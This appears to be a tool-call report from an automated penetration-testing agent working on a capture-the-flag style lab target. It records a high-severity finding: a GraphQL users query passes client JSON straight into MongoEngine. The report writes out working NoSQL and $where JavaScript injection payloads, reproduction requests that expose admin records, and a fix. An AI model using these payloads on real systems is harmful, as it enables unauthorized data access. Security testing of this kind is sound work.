# Tool Call Report: cybersecurity-risk

## Basic Info

- **Tool**: cybersecurity-risk
- **Call ID**: tool-call-f45e89b15faae9e12b216c58
- **Identifier**: risk_idor_admin_exposure

## Parameters

### Parsed Parameters (YAML)

``````````yaml
evidence: '同一入口单变量对照：前端默认 search={"email":{"$regex":".*@heytheregotrythis.com"},"is_admin":false} 仅返回 user1-3（200/455 字节）；改为 search={"is_admin": true} 后 200/238 字节直接返回 admin/admin@heytheregotrythis.com 与 admin2/admin2@goodyoutriedsomethingelse.com；search=""{}"" 返回 200/553 字节全部 5 条；search={"__raw__":{"$where":"this.username==''admin''"}} 返回 200/125 字节仅 admin；$where 抛错时 400 响应回显完整文档 JSON（含 _id 与字段）。'
parameter: GraphQL users(search, options) 的 search 参数（JSON 字符串，服务端 json.loads 后 ** 展开进 MongoEngine 查询）
payload: '{"is_admin": true}；{"__raw__":{"$where":"this.username==''admin''"}}；{"__raw__":{"$where":"throw new Error(JSON.stringify(this))"}}'
reproduction: '1) POST /api/users，Content-Type: application/json，body={"query":"query { users(search: \"{}\", options: \"{}\") { username email } }"} 作为基线，返回 user1-3。2) 将 search 改为 {"is_admin": true}，同请求重放，响应 200 并返回 admin 与 admin2 两条 is_admin 记录（附报文为本次实测）。3) 将 search 改为 {"__raw__":{"$where":"this.username==''admin''"}}，仅返回 admin，证明客户端可注入任意 Mongo 操作符与服务端 JS。4) 将 $where 改为 throw new Error(JSON.stringify(this))，400 响应回显完整文档 JSON。'
request-file: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-194610_pid1504008/temp/http-request-2836692480.txt
response-file: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-194610_pid1504008/temp/http-response-3780971179.txt
runtime_id: f07573a0-f3d5-4a85-983d-4bd04dc5f051
severity: high
solution: 对 search/options 使用白名单字段与类型校验，禁止把客户端 JSON 直接 ** 展开进 ORM 查询；移除 __raw__/$where 通道，禁用服务端 JS 执行；服务端强制附加 is_admin 过滤而不是依赖前端传参；异常统一捕获且不返回数据库原始错误信息。
summary: '/api/users 的 GraphQL users 查询把客户端传入的 search 字符串 json.loads 后直接展开进 MongoEngine 查询，过滤条件（含 is_admin、$ne、$regex 与 __raw__.$where）完全由客户端控制，未做任何鉴权或字段白名单。攻击者可用 search={"is_admin": true} 或空对象 {} 绕过前端 is_admin:false 限制，稳定读取被隐藏的 admin/admin@heytheregotrythis.com 与 admin2/admin2@goodyoutriedsomethingelse.com 记录；进一步可用 __raw__.$where 执行服务端 JS 并通过抛错回显完整文档内容。'
target: http://127.0.0.1:5003/api/users
title: 用户列表接口过滤条件完全可控导致越权读取 admin 记录 / IDOR via fully client-controlled Mongo filter (with $where JS injection)
type: unauth-access
``````````

## Execution Result Preview

``````````
RESULT:
{
  "operation": "save_risk",
  "operation_status": "completed",
  "risk_hash": "57b695234ee0d32c5220db6646ca5240"
}

OBSERVATIONS:
[risk][HIGH] IDOR via fully client-controlled Mongo filter (with $where JS injection) | URL: 127.0.0.1:5003/api/users | Type: unauth-access


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-194610_pid1504008/aispace/1529_session_20261215_a0544/task_plan-taskcb1a3193-4c40-4d1b-91b6-a7ae2df5d86d_取得_flag_并落档/tool_calls/33_cybersecurity-risk_risk_idor_admin_exposure/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-194610_pid1504008/aispace/1529_session_20261215_a0544/task_plan-taskcb1a3193-4c40-4d1b-91b6-a7ae2df5d86d_取得_flag_并落档/tool_calls/33_cybersecurity-risk_risk_idor_admin_exposure/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-194610_pid1504008/aispace/1529_session_20261215_a0544/task_plan-taskcb1a3193-4c40-4d1b-91b6-a7ae2df5d86d_取得_flag_并落档/tool_calls/33_cybersecurity-risk_risk_idor_admin_exposure/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-194610_pid1504008/aispace/1529_session_20261215_a0544/task_plan-taskcb1a3193-4c40-4d1b-91b6-a7ae2df5d86d_取得_flag_并落档/tool_calls/33_cybersecurity-risk_risk_idor_admin_exposure/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-194610_pid1504008/aispace/1529_session_20261215_a0544/task_plan-taskcb1a3193-4c40-4d1b-91b6-a7ae2df5d86d_取得_flag_并落档/tool_calls/33_cybersecurity-risk_risk_idor_admin_exposure/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-194610_pid1504008/aispace/1529_session_20261215_a0544/task_plan-taskcb1a3193-4c40-4d1b-91b6-a7ae2df5d86d_取得_flag_并落档/tool_calls/33_cybersecurity-risk_risk_idor_admin_exposure/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-194610_pid1504008/aispace/1529_session_20261215_a0544/task_plan-taskcb1a3193-4c40-4d1b-91b6-a7ae2df5d86d_取得_flag_并落档/tool_calls/33_cybersecurity-risk_risk_idor_admin_exposure/manifest.json)
